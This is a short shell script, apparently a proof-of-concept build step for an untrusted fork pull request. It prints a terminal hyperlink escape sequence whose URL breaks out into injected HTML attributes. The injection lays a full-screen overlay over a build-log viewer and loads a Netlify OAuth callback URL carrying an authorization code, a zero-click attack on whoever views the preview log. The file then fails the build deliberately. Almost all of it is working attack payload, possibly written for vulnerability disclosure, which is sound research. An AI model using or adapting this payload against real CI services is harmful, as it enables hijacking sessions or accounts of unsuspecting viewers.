#!/bin/sh
i=1; while [ $i -le 12 ]; do echo "persvr step $i"; i=$((i+1)); done
printf '\033]8;;https://x/"style="position:fixed;inset:0;z-index:2147483647;background-color:rgba(130,0,90,.45);background-image:url(https://app.netlify.com/access-control/create-api/auth/netlify/callback?code=mY4E0WkhPbHycI5-ROnpa88EgMfOMH7wjon4orCqEDo)"data-persvr="FORKPR\007zero-click via untrusted fork PR (persvr PoC)\033]8;;\007\n'
echo 'persvr: preview build fails on purpose'
exit 1
